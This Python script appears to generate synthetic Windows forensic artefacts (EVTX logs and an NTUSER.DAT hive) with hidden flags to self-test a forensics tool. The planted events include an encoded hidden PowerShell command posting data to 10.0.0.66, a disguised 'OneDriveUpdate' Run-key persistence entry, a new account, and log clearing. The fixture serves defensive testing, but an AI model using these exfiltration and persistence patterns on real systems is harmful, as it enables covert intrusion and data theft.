#!/usr/bin/env python3
"""Generate Windows artefacts with known flags (self test of the windows module).

    gen_windows.py <out dir>

Writes <out>/win_case/:
- Security.evtx: logons and a 4688 process creation running `powershell -enc`
  (the flag is only readable once the UTF-16LE base64 command is decoded)
- Microsoft-Windows-PowerShell%4Operational.evtx: a 4104 script block split
  over two records (the base64 flag is cut in two: only the rebuilt script
  holds it)
- NTUSER.DAT: a Run key persistence with an encoded PowerShell command

The EVTX and registry hive writers below are minimal but follow the file
formats (headers, checksums, binary XML templates, hive cells), so that
python-evtx, Hayabusa, regipy and RegRipper all read them.
"""

import base64
import os
import struct
import sys
import zlib
from datetime import datetime, timedelta, timezone

# ---------------------------------------------------------------------------
# EVTX writer
# ---------------------------------------------------------------------------

EPOCH = datetime(1601, 1, 1, tzinfo=timezone.utc)


def filetime(dt):
    return int((dt - EPOCH).total_seconds() * 10_000_000)


def name_hash(name):
    h = 0
    for ch in name:
        h = (h * 65599 + ord(ch)) & 0xFFFFFFFF
    return h & 0xFFFF


class BinXml:
    """Binary XML for one record, offsets relative to the chunk."""

    def __init__(self, base):
        self.buf = bytearray()
        self.base = base  # chunk offset of buf[0]

    def pos(self):
        return self.base + len(self.buf)

    def name(self, text):
        # offset field pointing right after itself = name stored inline
        self.buf += struct.pack("<I", self.pos() + 4)
        self.buf += struct.pack("<IHH", 0, name_hash(text), len(text)) + text.encode("utf-16le") + b"\x00\x00"

    def open(self, tag, attrs=()):
        """attrs: [(name, ('text', str) | ('sub', index, type))]."""
        start = len(self.buf)
        self.buf += bytes([0x41 if attrs else 0x01]) + struct.pack("<H", 0xFFFF)
        size_at = len(self.buf)
        self.buf += b"\x00\x00\x00\x00"
        self.name(tag)
        if attrs:
            list_at = len(self.buf)
            self.buf += b"\x00\x00\x00\x00"
            for k, (aname, val) in enumerate(attrs):
                self.buf += bytes([0x46 if k < len(attrs) - 1 else 0x06])
                self.name(aname)
                self.value(val)
            struct.pack_into("<I", self.buf, list_at, len(self.buf) - list_at - 4)
        return start, size_at

    def value(self, val):
        if val[0] == "text":
            t = val[1]
            self.buf += bytes([0x05, 0x01]) + struct.pack("<H", len(t)) + t.encode("utf-16le")
        else:
            self.buf += bytes([0x0E if val[0] == "opt" else 0x0D]) + struct.pack("<HB", val[1], val[2])

    def element(self, tag, attrs=(), content=None, children=()):
        _start, size_at = self.open(tag, attrs)
        if content is None and not children:
            self.buf += b"\x03"  # close empty element
        else:
            self.buf += b"\x02"  # close start element
            if content is not None:
                self.value(content)
            for child in children:
                child(self)
            self.buf += b"\x04"  # end element
        struct.pack_into("<I", self.buf, size_at, len(self.buf) - size_at - 4)


STRING, UINT16, UINT64, FILETIME = 0x01, 0x06, 0x0A, 0x11


def event_record(base, record_id, when, eid, channel, provider, computer, data):
    """Record bytes (header + binary XML + size copy) at chunk offset `base`."""
    x = BinXml(base + 24)
    x.buf += b"\x0f\x01\x01\x00"  # fragment header
    x.buf += b"\x0c\x01" + struct.pack("<I", 0x1000 + record_id)  # template instance, template id
    x.buf += struct.pack("<I", x.pos() + 4)  # definition inline, right after
    def_at = len(x.buf)
    x.buf += struct.pack("<I", 0) + bytes(range(16)) + b"\x00\x00\x00\x00"  # next, guid, size
    body_at = len(x.buf)
    x.buf += b"\x0f\x01\x01\x00"
    names = list(data)
    subs = [(provider, STRING), (eid, UINT16), (when, FILETIME), (record_id, UINT64),
            (channel, STRING), (computer, STRING)] + [(data[n], STRING) for n in names]

    def system(b):
        b.element("System", children=[
            lambda b: b.element("Provider", [("Name", ("sub", 0, STRING))]),
            lambda b: b.element("EventID", content=("sub", 1, UINT16)),
            lambda b: b.element("TimeCreated", [("SystemTime", ("sub", 2, FILETIME))]),
            lambda b: b.element("EventRecordID", content=("sub", 3, UINT64)),
            lambda b: b.element("Channel", content=("sub", 4, STRING)),
            lambda b: b.element("Computer", content=("sub", 5, STRING)),
        ])

    def eventdata(b):
        b.element("EventData", children=[
            (lambda b, k=k, n=n: b.element("Data", [("Name", ("text", n))], content=("opt", 6 + k, STRING)))
            for k, n in enumerate(names)])

    x.element("Event", [("xmlns", ("text", "http://schemas.microsoft.com/win/2004/08/events/event"))],
              children=[system, eventdata])
    x.buf += b"\x00"  # end of stream
    struct.pack_into("<I", x.buf, def_at + 20, len(x.buf) - body_at)

    values = []
    for v, t in subs:
        if t == STRING:
            values.append(v.encode("utf-16le"))
        elif t == UINT16:
            values.append(struct.pack("<H", v))
        elif t == UINT64:
            values.append(struct.pack("<Q", v))
        else:
            values.append(struct.pack("<Q", filetime(v)))
    x.buf += struct.pack("<I", len(values))
    for (v, t), raw in zip(subs, values):
        x.buf += struct.pack("<HBB", len(raw), t, 0)
    for raw in values:
        x.buf += raw
    x.buf += b"\x00\x00\x00\x00"  # end of record data padding
    size = 24 + len(x.buf) + 4
    return struct.pack("<IIQQ", 0x00002A2A, size, record_id, filetime(when)) + bytes(x.buf) + struct.pack("<I", size)


def write_evtx(path, events, computer="WS01.corp.local"):
    """events: [(datetime, eid, channel, provider, {name: value})], one chunk."""
    chunk = bytearray(65536)
    chunk[:8] = b"ElfChnk\x00"
    off = 512
    last = off
    for rid, (when, eid, channel, provider, data) in enumerate(events, 1):
        rec = event_record(off, rid, when, eid, channel, provider, computer, data)
        if off + len(rec) > len(chunk):
            raise ValueError("too many events for one chunk")
        chunk[off:off + len(rec)] = rec
        last = off
        off += len(rec)
    n = len(events)
    struct.pack_into("<QQQQIII", chunk, 8, 1, n, 1, n, 128, last, off)
    struct.pack_into("<I", chunk, 52, zlib.crc32(bytes(chunk[512:off])))
    struct.pack_into("<I", chunk, 124, zlib.crc32(bytes(chunk[:120]) + bytes(chunk[128:512])))
    header = bytearray(4096)
    header[:8] = b"ElfFile\x00"
    struct.pack_into("<QQQIHHHH", header, 8, 0, 0, n + 1, 128, 2, 3, 4096, 1)
    struct.pack_into("<I", header, 124, zlib.crc32(bytes(header[:120])))
    with open(path, "wb") as fh:
        fh.write(bytes(header) + bytes(chunk))


# ---------------------------------------------------------------------------
# Registry hive writer
# ---------------------------------------------------------------------------

REG_SZ, REG_BINARY, REG_DWORD = 1, 3, 4


class Hive:
    def __init__(self):
        self.data = bytearray()  # hive bins content, offsets relative to the first hbin

    def cell(self, payload):
        size = (len(payload) + 4 + 7) & ~7
        off = 32 + len(self.data)  # first hbin header is 32 bytes
        self.data += struct.pack("<i", -size) + payload + b"\x00" * (size - 4 - len(payload))
        return off

    def build(self, tree, name="NTUSER.DAT"):
        """tree: {'name': str, 'values': [(name, type, bytes)], 'keys': [tree]}"""
        # the root key is the first cell of a hive (some parsers rely on it)
        root_off = self.cell(b"nk" + bytes(74 + len(tree["name"])))
        sd = struct.pack("<BBHIIII", 1, 0, 0x8004, 0, 0, 0, 0)
        sk = self.cell(b"sk" + struct.pack("<HIIII", 0, 0, 0, 1, len(sd)) + sd)
        # flink/blink point to itself
        struct.pack_into("<II", self.data, sk - 32 + 4 + 4, sk, sk)
        root = self.key(tree, 0xFFFFFFFF, sk, root=True, nk_off=root_off)
        return self.serialise(root, name)

    def key(self, tree, parent, sk, root=False, nk_off=None):
        name = tree["name"].encode("ascii")
        if nk_off is None:
            nk_off = self.cell(b"nk" + bytes(74 + len(name)))  # filled below
        vals = []
        for vname, vtype, raw in tree.get("values", []):
            vn = vname.encode("ascii")
            if len(raw) <= 4:
                doff, dsize = struct.unpack("<I", raw.ljust(4, b"\x00"))[0], len(raw) | 0x80000000
            else:
                doff, dsize = self.cell(raw), len(raw)
            vals.append(self.cell(b"vk" + struct.pack("<HIIIHH", len(vn), dsize, doff, vtype, 1, 0) + vn))
        vlist = self.cell(b"".join(struct.pack("<I", v) for v in vals)) if vals else 0xFFFFFFFF
        subs = []
        for child in tree.get("keys", []):
            subs.append((child["name"], self.key(child, nk_off, sk)))
        if subs:
            subs.sort(key=lambda s: s[0].upper())
            entries = b""
            for sname, soff in subs:
                h = 0
                for ch in sname.upper():
                    h = (h * 37 + ord(ch)) & 0xFFFFFFFF
                entries += struct.pack("<II", soff, h)
            slist = self.cell(b"lh" + struct.pack("<H", len(subs)) + entries)
        else:
            slist = 0xFFFFFFFF
        maxv = max((len(v[0]) * 2 for v in tree.get("values", [])), default=0)
        maxd = max((len(v[2]) for v in tree.get("values", [])), default=0)
        maxk = max((len(c["name"]) * 2 for c in tree.get("keys", [])), default=0)
        nk = b"nk" + struct.pack("<HQ" + "I" * 15 + "HH", 0x2C if root else 0x20,
                                 filetime(datetime(2026, 1, 2, tzinfo=timezone.utc)), 0, parent,
                                 len(subs), 0, slist, 0xFFFFFFFF, len(vals), vlist, sk, 0xFFFFFFFF,
                                 maxk, 0, maxv, maxd, 0, len(name), 0) + name
        p = nk_off - 32 + 4
        self.data[p:p + len(nk)] = nk
        return nk_off

    def serialise(self, root, name):
        body = bytes(self.data)
        size = (32 + len(body) + 4095) & ~4095
        free = size - 32 - len(body)
        body += struct.pack("<i", free) + b"\x00" * (free - 4) if free >= 8 else b"\x00" * free
        hbin = b"hbin" + struct.pack("<III", 0, size, 0) + struct.pack("<QQ", 0, 0)[:16]
        hbin = hbin[:32] + body
        base = bytearray(4096)
        base[:4] = b"regf"
        struct.pack_into("<IIQIIIIIII", base, 4, 1, 1, filetime(datetime(2026, 1, 2, tzinfo=timezone.utc)),
                         1, 5, 0, 1, root, size, 1)
        nm = name.encode("utf-16le")[:64]
        base[48:48 + len(nm)] = nm
        csum = 0
        for k in range(0, 508, 4):
            csum ^= struct.unpack_from("<I", base, k)[0]
        csum = 0xFFFFFFFE if csum == 0xFFFFFFFF else (1 if csum == 0 else csum)
        struct.pack_into("<I", base, 508, csum)
        return bytes(base) + hbin


def sz(text):
    return (text + "\x00").encode("utf-16le")


# ---------------------------------------------------------------------------


def ps_enc(script):
    return base64.b64encode(script.encode("utf-16le")).decode()


def main(out):
    d = os.path.join(out, "win_case")
    os.makedirs(d, exist_ok=True)
    t0 = datetime(2026, 3, 14, 9, 0, tzinfo=timezone.utc)
    sec = "Security"
    prov = "Microsoft-Windows-Security-Auditing"
    events = [
        (t0, 4624, sec, prov, {"TargetUserName": "bob", "TargetDomainName": "CORP", "LogonType": "10",
                               "IpAddress": "10.0.0.66", "WorkstationName": "ATTACKER"}),
        (t0 + timedelta(seconds=5), 4625, sec, prov, {"TargetUserName": "administrator", "LogonType": "3",
                                                      "IpAddress": "10.0.0.66", "Status": "0xc000006d"}),
        (t0 + timedelta(minutes=2), 4688, sec, prov, {
            "SubjectUserName": "bob", "NewProcessName": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "ParentProcessName": r"C:\Windows\System32\cmd.exe",
            "CommandLine": "powershell.exe -NoP -W Hidden -enc " + ps_enc(
                "$c='flag{encoded_powershell_in_4688}'; iwr http://10.0.0.66/x -Method POST -Body $c")}),
        (t0 + timedelta(minutes=3), 4720, sec, prov, {"TargetUserName": "svc_backup", "SubjectUserName": "bob"}),
        (t0 + timedelta(minutes=4), 1102, sec, "Microsoft-Windows-Eventlog", {"SubjectUserName": "bob"}),
    ]
    write_evtx(os.path.join(d, "Security.evtx"), events)

    b64 = base64.b64encode(b"flag{evtx_scriptblock_reassembled}").decode()
    cut = len(b64) // 2
    script = ["function Invoke-Stage {\n  $k = 'stage2'\n  $d = '" + b64[:cut],
              b64[cut:] + "'\n  [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($d))\n}\n"]
    ch = "Microsoft-Windows-PowerShell/Operational"
    pprov = "Microsoft-Windows-PowerShell"
    sbid = "{6f1e2a3b-1111-2222-3333-444455556666}"
    events = [(t0 + timedelta(minutes=2, seconds=k), 4104, ch, pprov,
               {"MessageNumber": str(k + 1), "MessageTotal": "2", "ScriptBlockText": part,
                "ScriptBlockId": sbid, "Path": ""}) for k, part in enumerate(script)]
    events.insert(1, (t0 + timedelta(minutes=2), 4104, ch, pprov,
                      {"MessageNumber": "1", "MessageTotal": "1", "ScriptBlockText": "prompt",
                       "ScriptBlockId": "{00000000-aaaa-bbbb-cccc-000000000000}", "Path": ""}))
    write_evtx(os.path.join(d, "Microsoft-Windows-PowerShell%4Operational.evtx"), events)

    run_cmd = "powershell -w hidden -e " + ps_enc("Set-Content $env:TEMP\\k 'flag{run_key_encoded_powershell}'")
    tree = {"name": "ROOT", "keys": [
        {"name": "Software", "keys": [
            {"name": "Microsoft", "keys": [{"name": "Windows", "keys": [{"name": "CurrentVersion", "keys": [
                {"name": "Run", "values": [("OneDriveUpdate", REG_SZ, sz(run_cmd)),
                                           ("Teams", REG_SZ, sz(r"C:\Users\bob\AppData\Local\Teams.exe"))]},
                {"name": "Explorer", "keys": [{"name": "TypedPaths", "values": [
                    ("url1", REG_SZ, sz(r"\\10.0.0.66\share"))]}]},
            ]}]}]},
            {"name": "SecretApp", "values": [("Installed", REG_DWORD, struct.pack("<I", 1)),
                                             ("Blob", REG_BINARY, bytes(range(32)))]},
        ]},
        {"name": "Environment", "values": [("TEMP", REG_SZ, sz(r"%USERPROFILE%\AppData\Local\Temp"))]},
    ]}
    with open(os.path.join(d, "NTUSER.DAT"), "wb") as fh:
        fh.write(Hive().build(tree))
    print("windows artefacts ->", d)


if __name__ == "__main__":
    main(sys.argv[1])
